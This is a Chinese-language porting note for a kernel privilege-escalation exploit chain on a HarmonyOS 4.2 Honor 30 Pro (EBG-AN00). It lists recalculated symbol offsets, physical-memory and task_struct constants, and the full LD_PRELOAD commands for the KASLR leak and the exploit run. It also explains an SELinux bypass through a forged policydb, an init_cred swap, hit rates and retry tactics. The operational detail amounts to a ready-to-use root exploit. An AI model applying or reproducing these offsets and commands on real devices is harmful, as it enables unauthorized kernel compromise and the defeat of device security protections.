# EBG-AN00 适配点总结

> 基线：本仓库 `main`@`a617566` 的 NOH-AN00 工程（`IonStack-HW/`，target = `WLZ-AN00`）
> 目标机：荣耀 30 Pro **EBG-AN00**（Kirin 990 5G），HarmonyOS 4.2.0.121(C00E121R4P4)，内核 5.10.43（build 2025-11-27）
> 落地分支：`dev_ebg_ah00`
> 本文只讲"为了换机型改了什么、为什么必须改"，实测过程见 `EBG-NOTES.md`。
> 注：`IonStack-HW/` 已从本分支删除，历史版本见 `main`@`a617566`（tag `noh-final`）；下文所有 `IonStack-HW/...` 路径均指该历史版本，仅作对照。

---

## 0. 一句话结论

**同一 CVE、同一内核版本、同一加固面，但没有一个符号偏移能照抄。**

适配的全部工作量 = **4 类常量重算 + 1 处构建解耦 + 1 个 KASLR 交接约定**；
攻击路径和载荷里的结构体布局（`file_operations`、`configfs_buffer`、`rt_mutex_waiter`、`struct page`）**完全不动**。

| 适配层 | 改动量 | 是否必须 |
| --- | --- | --- |
| A. 符号偏移表（54 项） | 全部重算 | 必须，否则野写 |
| B. 物理地址布局常量（4 项） | 全部改值 | 必须，否则整条链偏移 |
| C. `task_struct` 内部偏移（7 项） | +0x38~+0x40 | 必须，否则 rt_mutex 链炸 |
| D. 构建期 target include | 1 行解耦 | 自己编译时必做 |
| E. KASLR slide 交接 | 换二进制 + 传 `SLIDE_BASE` | 必须 |
| F. 运行期 env 契约 | 照抄 LIO/EBG 契约 | 必须 |

---

## 1. 先划边界：哪些**没**变

这是能复用的前提，也是判断"要不要重新适配"的第一道筛子。

| 项 | NOH-AN00 | EBG-AN00 | 结论 |
| --- | --- | --- | --- |
| 内核版本 | 5.10.43 | 5.10.43 | 同源分支 |
| SoC | Kirin 990 | Kirin 990 5G | 同家族 |
| `CONFIG_CFI_CLANG` | y | y（+`_SHADOW`） | CFI 表必须绕过，同 |
| `CONFIG_KPROBES` | 未开 | `is not set` | KernelSU 两条路都不通 |
| `CONFIG_HW_FUTEX_PI` | y | y | futex PI 链可用 |
| `CONFIG_PANIC_ON_OOPS` | y | y（`=1`） | **一次失败就是重启** |
| `CONFIG_ARM64_VA_BITS` | 39 | 39 | 地址空间划分同 |
| `CONFIG_RANDOMIZE_BASE` | y | y | KASLR 需泄漏 |
| `CONFIG_ASHMEM` / `HHEE` / `HARDENED_USERCOPY` | y | y | 同 |
| SELinux | Enforcing | Enforcing | 需 hvc3 放行 |
| 攻击路径 | `ashmem_misc.fops` 劫持 → configfs 原语 → 换 `init_cred` | 同 | **路径不变** |
| `file_operations` 布局（0x50 ioctl / 0x70 open / 0xE0 show_fdinfo …） | — | 完全相同 | 载荷可直接用 |
| `configfs_buffer` 布局（16/64/72/80/84） | — | 完全相同 | 同上 |
| `rt_mutex_waiter` / `struct page` / 假页布局 | — | 完全相同 | 同上 |

一句话：**内核加固面和 struct 布局同构，只有"符号落在哪"和"物理内存从哪开始"变了。**

---

## 2. 适配点 A：符号偏移表必须逐符号重算

- NOH 侧：`IonStack-HW/src/target_rt.c` 的 `TGT_*` 表，**54 项**（含 slide 辅助符号）。
- EBG 侧：`targets/EBG-AN00/target.h` 里直接 `#define`（123 个 `*_OFF` 宏，其中真正的符号类 52 个）。
- 换算口径：`off = symbol - _text`，`_text` 取运行期泄漏值（本项目为 `0xffffffecc0280000`）。

### 2.1 关键结论：**不存在统一 slide**

如果 delta 是常数，改一个基址就行。实测不是：

| 分组 | 代表符号 | NOH | EBG | delta |
| --- | --- | --- | --- | --- |
| .rodata 头部整簇 | `security_hook_heads` | `0x28209f8` | `0x26209f8` | **-0x200000** |
| 同簇 | `kmalloc_caches` / `memstart_addr` | `0x28204d0` / `0x2820378` | `0x26204d0` / `0x2620378` | -0x200000（三连一致） |
| 函数体微差 | `configfs_read_iter` / `configfs_write_bin_iter` | `0x5931cc` / `0x5940d0` | `0x593238` / `0x59413c` | **+0x6C** |
| 同簇 | `copy_splice_read` | `0x4d9310` | `0x4d9358` | +0x48 |
| cred / cache 簇 | `mm_cachep` / `task_struct_cachep` / `cred_jar` / `root_task_group` | `0x3d199c0` / `0x3d199c8` / `0x3d1a6d0` / `0x3d1c780` | `0x3c839c0` / `0x3c839c8` / `0x3c846d0` / `0x3c86780` | **-0x96000** |
| 全局对象 | `init_task` | `0x36e4940` | `0x34947c0` | -0x250180 |
| 同簇 | `panic_on_warn` / `memblock` | `0x36d2de4` / `0x3aa7fc0` | `0x3482de4` / `0x38575e8` | -0x250000 / -0x2509D8 |
| SELinux 簇 | `selinux_state`(`enforcing`) / `selinux_avc` | `0x3e57fe8` / `0x3e567a0` | `0x3e13ae8` / `0x3e122a0` | **-0x44500** |
| 页帧 | `max_pfn` / `mem_section` | `0x3e3fa50` / `0x3e3fbb0` | `0x3dfbad0` / `0x3dfbc38` | -0x43F80 / -0x43F78 |
| 散落 | `noop_llseek` | `0x474ca0` | `0x466d38` | -0xDF68 |

这些 delta 之间没有倍数关系（`-0x200000` / `-0x96000` / `-0x250180` / `-0x44500` 混在一起），
说明两份镜像的段内内容本身就不同 —— **只能逐符号重算，不能套一个全局偏移**。

### 2.2 EBG 侧真值抽样（已在本机 kallsyms 交叉校验）

| 宏 | EBG 值 | 宏 | EBG 值 |
| --- | --- | --- | --- |
| `ASHMEM_MISC_FOPS_OFF` | `0x03b03108` | `ASHMEM_FOPS_OFF` | `0x02ed2bd0` |
| `ASHMEM_MISC_OFF`（miscdevice 本体） | `0x03b02ab8` | `ASHMEM_IOCTL_OFF` | `0x01115bec` |
| `CONFIGFS_READ_ITER_OFF` | `0x00593238` | `CONFIGFS_BIN_WRITE_ITER_OFF` | `0x0059413c` |
| `INIT_CRED_OFF` | `0x034a46a8` | `INIT_TASK_OFF` | `0x034947c0` |
| `SECURITY_HOOK_HEADS_OFF` | `0x026209f8` | `KMALLOC_CACHES_OFF` | `0x026204d0` |
| `SELINUX_STATE_OFF` | `0x03e13ae8` | `SELINUX_POLICY_OFF`（`selinux_state` 内偏移） | `0x50`（同） |
| `PANIC_ON_WARN_OFF` | `0x03482de4` | `CPU_POSSIBLE_MASK_OFF` | `0x03482e08` |

> 注意 `ashmem_misc` 与 `ashmem_misc.fops` 差 `0x10`，是 `struct miscdevice` 里 `fops` 的字段偏移，
> 不是两个独立符号；校验时别拿错基准（本项目 §4 表里用的是符号本体 `0x3b030f8`）。

---

## 3. 适配点 B：物理地址布局 4 个常量

偏移对了也可能整条链歪 —— 这一层是 `p0` profile 的地基。

| 宏 | NOH (WLZ) | EBG | 为什么必须改 |
| --- | --- | --- | --- |
| `P0_PHYS_OFFSET` | `0x0` | **`0x40000000`** | EBG 的 `memstart_addr = 1G`，DRAM 从物理 1G 起；NOH 从 0 起。phys→virt 换算整体平移 1G |
| `P0_KERNEL_PHYS_LOAD` | `0xa8000000` | **`0x40000000`** | 内核镜像物理加载点不同；照抄会让 `p0 profile` 全部偏 |
| `KERNELSNITCH_IDENTITY_END` / `DIRECT_MAP_END` | `0xffffffc000000000`（256G） | **`0xffffff9000000000`**（64G） | 扫描窗口按实际 direct map 收窄，越界扫会踩空洞 |
| `VMEMMAP_START` | `0xfffffffefde00000` | **`0xfffffffeffe00000`** | vmemmap 基址差 +32MB；NOH 注释里那句"旧值 `0xfffffffeffe00000` 高 32MB"是从 EBG 侧抄来的，对 EBG 不成立（EBG 就是 `ffe00000`） |
| `DATA_DUMP_LO` / `HI`（`_sdata` / `__bss_stop`） | `0x36c3000` / `0x4328910` | `0x3473000` / `0x42eff58` | 数据段扫描边界，跟着符号表一起变 |

> 历史坑（上游记录 #3）：最初照抄 LIO 的 `P0_KERNEL_PHYS_LOAD = 0x40200000`，
> 导致 `p0 profile` **所有偏移 +0x200000**。症状是"看起来都读到了，但每个值都差 2MB"。

---

## 4. 适配点 C：`task_struct` 内部偏移（+0x38 ~ +0x40）

假任务要挂进 `rt_mutex` 链，这组偏移错一个字节就是 requeue 里 PANIC。

| 宏 | NOH | EBG | delta |
| --- | --- | --- | --- |
| `FAKE_TASK_TASK_GROUP_OFF` | `0x0408` | `0x0448` | +0x40 |
| `FAKE_TASK_PI_LOCK_OFF` | `0x0894` | `0x08d4` | +0x40 |
| `FAKE_TASK_PI_WAITERS_OFF` | `0x08a8` | `0x08e8` | +0x40 |
| `FAKE_TASK_PI_TOP_TASK_OFF` | `0x08b8` | `0x08f0` | +0x38 |
| `FAKE_TASK_ON_RQ_OFF` | `0x0464` | `0x04a4` | +0x40 |
| `FAKE_TASK_CPUS_PTR_OFF` | `0x0468` | `0x04a8` | +0x40 |
| `FAKE_TASK_PI_BLOCKED_ON_OFF` | `0x0900` | `0x0900` | 0 |
| `FAKE_TASK_PRIO_OFF` / `NORMAL_PRIO` | `0x0124` / `0x012c` | 同 | 0 |

- 根因：两边都是 5.10.43，但厂商 config/字段排布不同（不是 `THREAD_INFO_IN_TASK` 的锅，双方都 `=y`），
  `sched_task_group` 之前的字段多了 `0x40`，后面整组跟着平移。
- **待确认项**：NOH 文件里 `FAKE_TASK_PI_TOP_TASK_OFF = 0x08b8`，但它自己的注释写
  `ldr x8, [x19, #2288]`（= `0x8f0`）；EBG 侧 `0x08f0` 与注释一致。
  两份注释同源 → NOH 这组里至少 `pi_top_task` 是陈旧的（本次未在 NOH 上复验，标记为疑点，不影响 EBG）。

---

## 5. 适配点 D：构建期 target include 必须解耦

| | 写法 | 后果 |
| --- | --- | --- |
| NOH（`IonStack-HW/src/offset.h:1`） | `#include "targets/WLZ-AN00/target.h"` **硬编码** | 换了 `target.h` 也不生效，编出来仍写 WLZ 的地址 |
| EBG（`lion-port/src/offset.h`） | `#ifndef TARGET_HEADER_NAME` 默认 `targets/LIO-AL00/`，构建时 `-DTARGET_HEADER_NAME="targets/<T>/target.h"` | 一个 `PROJECT=EBG-AN00` 就能切 |

症状：CFI `misc_fops mismatch`，日志里能看到 `write_target=...` 指向别人的地址（上游坑 #1）。

> 本次落地**没有自己编译**（本机无 NDK），直接用 EBG 仓库 `repro/bin/` 的预编译二进制，
> 所以这条是"**将来要把 `IonStack-HW` 自己编出 EBG 版时必做**"。

---

## 6. 适配点 E：KASLR slide 的交接约定

- NOH 的 `slide` 走 tracefs 调用者匹配（`SLIDE_TRACEFS_WORKER_CALLER_OFF 0x102ea0`）。
- EBG 上上游记录：LIO 版 `slide` `votes=0 → no confident base`，8 次 attempt 全灭。
- 演变成**两段式交接**：

```
# 1) 干跑泄漏（不碰内核对象，安全）
HKIP_GATE_PATH_ENV=/data/local/tmp/.hkip_oc FOPS_PAGE_DRY_RUN=1 \
  LD_PRELOAD=/data/local/tmp/slideonly.so /system/bin/true
# → [+] slide-kaslr-ok source=forced base=ffffffecc0280000

# 2) 把 base 喂给主 exploit
... SLIDE_BASE=0xffffffecc0280000 /system/bin/true
```

本次实测 `base = 0xffffffecc0280000`，与 root 后 `/proc/kallsyms` 的 `_text` 一致 —— 这条交接是对的。

---

## 7. 适配点 F：运行期 env 契约（照 EBG/LIO，不是 NOH 的）

```
LD_PRELOAD=/data/local/tmp/cve_ebg.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 \
SVC_CTX_NAME=off SVC_PERM=1 EXPLOIT_ATTEMPTS=2 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 \
SLIDE_BASE=0x<base> /system/bin/true
```

| 变量 | 作用 |
| --- | --- |
| `ROOTSVC=1` | 起 relay（abstract socket `wlz_hu_v3`）+ 换 `init_cred` |
| `SVC_SID=73` | EBG 上 `u:r:shell:s0` 的 SID |
| `SVC_FINAL_INIT=1` | 不 fork 的收尾路线 |
| `SVC_PERM=1` | 走 hvc3 伪造 policydb → 行为级 permissive（`getenforce` 仍显示 Enforcing 属正常） |
| `SKIP_CGROUP=1` / `SKIP_HU=1` / `NO_KEEPER=1` | 跳过会额外踩内存的附加阶段，提高命中率 |
| `SLIDE_BASE` | 上面的交接值 |

两条必须记住的运维前提：

1. **必须 `setsid`/`nohup` 起**：前台跑，adb 会话一断 relay 就跟着死（`hu` 找不到 socket，退回 `/dev/.hagisk_dev/su.cmd` 报 127）。
2. Git Bash 下所有 adb 路径要 `MSYS_NO_PATHCONV=1`，否则 `/data/local/tmp/x` 被改写成 `C:/...`。

---

## 8. 适配点 G：失败语义（真正限制节奏的东西）

- CFI `misc_fops mismatch` 后，代码会写 `/data/local/tmp/.cve_miscfops_poison`，**同一 boot 内拒绝重试**。
- 即：**一个 boot 只有一次机会**，失败只能 `adb reboot`（不是 panic，是主动重启）。
- 本次两发：第 1 发 mismatch（poison）；重启后第 2 发 **47s 命中**。
- 命中率约 50%（与上游记录一致）。**不要在同一个 boot 上反复调参** —— 那只会把 `pi_blocked_on` 残渣攒到 panic。

---

## 9. 适配验收方法（可复用）

5 个符号、全 MATCH 才算"这份 `target.h` 与本机镜像对得上"：

```bash
adb shell 'su -c "grep -E \" (_text|security_hook_heads|selinux_state|init_cred)$\" /proc/kallsyms"'
```

| 符号 | 实测（`_text=0xffffffecc0280000`） | `base+off` | 判定 |
| --- | --- | --- | --- |
| `security_hook_heads` | `...c28a09f8` | `0x26209f8` | MATCH |
| `ashmem_misc` | `...c3d830f8` | `0x3b030f8` | MATCH |
| `ashmem_fops` | `...c3152bd0` | `0x2ed2bd0` | MATCH |
| `init_cred` | `...c37246a8` | `0x34a46a8` | MATCH |
| `selinux_state` | `...c4093ae8` | `0x3e13ae8` | MATCH |

> `ashmem_misc` 符号本体是 `0x3b030f8`，`ASHMEM_MISC_FOPS_OFF=0x3b03108` 是 `+0x10` 的 `fops` 字段，两者都要对上。

---

## 10. 换镜像（OTA/换机）时的 checklist

> `../ebg-temproot.sh` 已在 step 0 内置闸门：比对 `ro.product.model` + `uname -r` + `uname -v`
> 里的 build 日期，不一致会**直接拒绝执行**（不会白白打废一个 boot 机会）；
> 提权后还有 5 符号偏移自检，不一致则跳过 Magisk 安装。要强行继续用 `--force-offsets`。
> 另外：**偏移表绑定的是内核 build，不是机型** —— 同型号 OTA 升过级同样要重算。

1. `adb shell getprop ro.build.display.id; uname -v` → 确认内核 build 是否变了。
2. `adb pull /proc/config.gz` → 比对 §1 那 10 项；任一项翻转（尤其 `PANIC_ON_OOPS`、`KPROBES`、`CFI`）就要重评整条链。
3. 干跑泄漏 `_text`，拿 `off = symbol - _text` 重算 54 个符号。
4. 用 §9 的 5 符号做 5/5 校验；不是 5/5 就不要往下打。
5. 校验 `memstart_addr`（`/proc/iomem` 首行或 kallsyms），重算 §3 四个常量。
6. 反汇编 `copy_process()` / `remove_waiter()` 复核 §4 那组 `task_struct` 偏移 —— **不要抄任何机型的值**。

---

## 11. 未适配 / 已知风险

- **Zygisk Next + LSPosed 未装**：`oc_zygisk.sh` 依赖 `/data/adb/modules/zygisksu` 与 Vector 模块 zip，EBG 仓库不含，需从上游 release 取。
- **无持久化**：root/Magisk 全在内存（ramdisk live），重启即消失；`su` 需要 `policies` 给 uid 2000 授权。
- **`task_struct` 的 `pi_top_task` 矛盾点**（§4）未在 NOH 上复验。
- **适配是"符号级"而非"代码级"**：本次用 EBG 预编译 bin；若将来自己编 `IonStack-HW`，§5 的 include 解耦是硬门槛。
